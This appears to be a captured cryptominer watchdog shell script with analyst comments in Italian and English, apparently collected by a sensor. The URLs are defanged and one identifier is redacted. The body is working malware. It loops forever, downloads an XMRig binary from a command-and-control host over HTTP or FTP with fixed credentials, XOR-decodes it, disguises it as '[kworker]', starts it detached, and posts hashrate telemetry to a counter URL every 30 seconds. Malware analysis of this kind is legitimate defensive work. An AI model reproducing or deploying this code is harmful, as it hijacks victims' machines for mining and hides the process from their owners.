#!/bin/sh
# watch.sh: guardiano del miner scritto in /tmp/.x/watch.sh via base64 (cattura completa, 2026-12-08 20:42 UTC).
# <SENSOR> = identifier derived from the target IP (redacted). URLs defused. DO NOT EXECUTE.
#
# Note di analisi:
# - decode(): with PL=*.bin the file is first MOVED to the destination, then the XOR reads
#   a source that no longer exists. The server now serves /look/xmrig.bin already in clear
#   (SHA-256 b20f39fc..., identical to the official XMRig 6.26.0): the key Jv42 is only needed for xmrig.x.
#   Effetto del bug: con python3 lo XOR fallisce senza toccare la destinazione e il miner parte;
#   senza python3 i rami perl e xxd aprono comunque in scrittura la destinazione e la svuotano,
#   so the "> 1 MB and ELF magic" check fails and the loop re-downloads every 30 s.
# - Every 30 s it reports to the counter pg.vietnam852[.]com:88/count/xmr.php
#   MID|hashrate|share accettate|0|pool|rx/0|0|0  (telemetria del bot, non un download).
# - Il percorso FTP usa credenziali fisse 123:123 sullo stesso host.
D=/tmp/.x; C2=k.vietnam852[.]com; MID=pg<SENSOR>; PL=/look/xmrig.bin
mkdir -p $D
decode() {
  case "$PL" in
    *.bin) mv -f "$1" "$2" 2>/dev/null ;;
  esac
  if command -v python3 >/dev/null 2>&1; then
    python3 - "$1" "$2" "Jv42" <<'PYEOF' 2>/dev/null
import sys
src, dst, k = sys.argv[1], sys.argv[2], sys.argv[3].encode()
d = open(src, "rb").read()
open(dst, "wb").write(bytes(c ^ k[i % len(k)] for i, c in enumerate(d)))
PYEOF
  elif command -v perl >/dev/null 2>&1; then
    perl -e 'my $k="Jv42"; open(F,"<",$ARGV[0]); binmode F; local $/; my $d=<F>; close F; my $o=""; my $i=0; for my $c (split //,$d){ $o.=chr(ord($c)^ord(substr($k,$i++%length($k),1))); } open(O,">",$ARGV[1]); binmode O; print O $o; close O;' "$1" "$2" 2>/dev/null
  elif command -v xxd >/dev/null 2>&1 && command -v awk >/dev/null 2>&1; then
    LEN=$(printf '%s' "Jv42" | wc -c)
    xxd -p -c 1 "$1" | awk -v k="Jv42" -v kl="$LEN" 'BEGIN{split(k,a,"")} {v=strtonum("0x"$1); c=substr(k,(NR-1)%kl+1,1); printf "%02x", xor(v, index(" !\"#$%&\x27()*+,-./0123456789:;<=>?@ABCDEFGHIJKLMNOPQRSTUVWXYZ[\\]^_`abcdefghijklmnopqrstuvwxyz{|}~", c)+31)}' 2>/dev/null | xxd -r -p > "$2" 2>/dev/null
  fi
  SZ=$(stat -c%s "$2" 2>/dev/null || echo 0)
  [ "$SZ" -gt 1000000 ] || return 1
  [ "$(head -c 4 "$2" 2>/dev/null | od -An -tx1 | tr -d ' \n')" = "7f454c46" ] || return 1
  return 0
}
while true; do
  if ! pgrep -f "$D/\[kworker\]" >/dev/null 2>&1; then
    SZ=$(stat -c%s "$D/[kworker]" 2>/dev/null || echo 0)
    E0=$(head -c 4 "$D/[kworker]" 2>/dev/null | od -An -tx1 | tr -d ' \n')
    if [ "$SZ" -lt 1000000 ] || [ "$E0" != "7f454c46" ]; then
      rm -f "$D/.pl.tmp" "$D/[kworker].n"
      ( curl -fsSL -m 150 "hxxp://$C2:88$PL" -o "$D/.pl.tmp" 2>/dev/null || \
        wget -q -T 150 -O "$D/.pl.tmp" "hxxp://$C2:88$PL" 2>/dev/null || \
        curl -fsSL -m 150 "fxp://123:123@$C2$PL" -o "$D/.pl.tmp" 2>/dev/null )
      if [ ! -s "$D/.pl.tmp" ]; then
        curl -fsSL -m 150 "hxxp://$C2:88/look/xmrig.bin" -o "$D/.pl.tmp" 2>/dev/null || \
        wget -q -T 150 -O "$D/.pl.tmp" "hxxp://$C2:88/look/xmrig.bin" 2>/dev/null
        [ -s "$D/.pl.tmp" ] && PL=/look/xmrig.bin
      fi
      if [ -s "$D/.pl.tmp" ] && decode "$D/.pl.tmp" "$D/[kworker].n"; then
        mv -f "$D/[kworker].n" "$D/[kworker]"
      else
        echo "decode/verify fail got=$(stat -c%s "$D/.pl.tmp" 2>/dev/null || echo 0)" >> "$D/watch.log"
      fi
      rm -f "$D/.pl.tmp" "$D/[kworker].n"
    fi
    SZ=$(stat -c%s "$D/[kworker]" 2>/dev/null || echo 0)
    ELF=$(head -c 4 "$D/[kworker]" 2>/dev/null | od -An -tx1 | tr -d ' \n')
    chmod +x "$D/[kworker]" 2>/dev/null
    if [ "$SZ" -gt 1000000 ] && [ "$ELF" = "7f454c46" ]; then
      cd "$D" && setsid nohup "$D/[kworker]" -c "$D/config.json" >> "$D/run.out" 2>&1 &
      echo "start miner size=$SZ" >> "$D/watch.log"
    else
      [ "$SZ" -gt 0 ] && echo "fetch/verify fail size=$SZ elf=$ELF" >> "$D/watch.log"
    fi
  fi
  HR=$(tail -5 "$D/xmr.log" 2>/dev/null | grep -o 'speed 10s/60s/15m [0-9.]*' | tail -1 | awk '{print $3}')
  [ -z "$HR" ] && HR=0
  POOL=$(grep -o 'new job from [^ ]*' "$D/xmr.log" 2>/dev/null | tail -1 | awk '{print $4}')
  [ -z "$POOL" ] && POOL="xmr-us-east1.nanopool[.]org:10343"
  ACC=$(grep -o 'accepted ([0-9]*/[0-9]*)' "$D/xmr.log" 2>/dev/null | tail -1 | grep -o '[0-9]*/[0-9]*' | cut -d/ -f1)
  [ -z "$ACC" ] && ACC=0
  ( curl -s -m 8 "hxxp://pg.vietnam852[.]com:88/count/xmr.php?data=$MID|$HR|$ACC|0|$POOL|rx/0|0|0" >/dev/null 2>&1 || wget -q -T 8 -O /dev/null "hxxp://pg.vietnam852[.]com:88/count/xmr.php?data=$MID|$HR|$ACC|0|$POOL|rx/0|0|0" >/dev/null 2>&1 )
  sleep 30
done
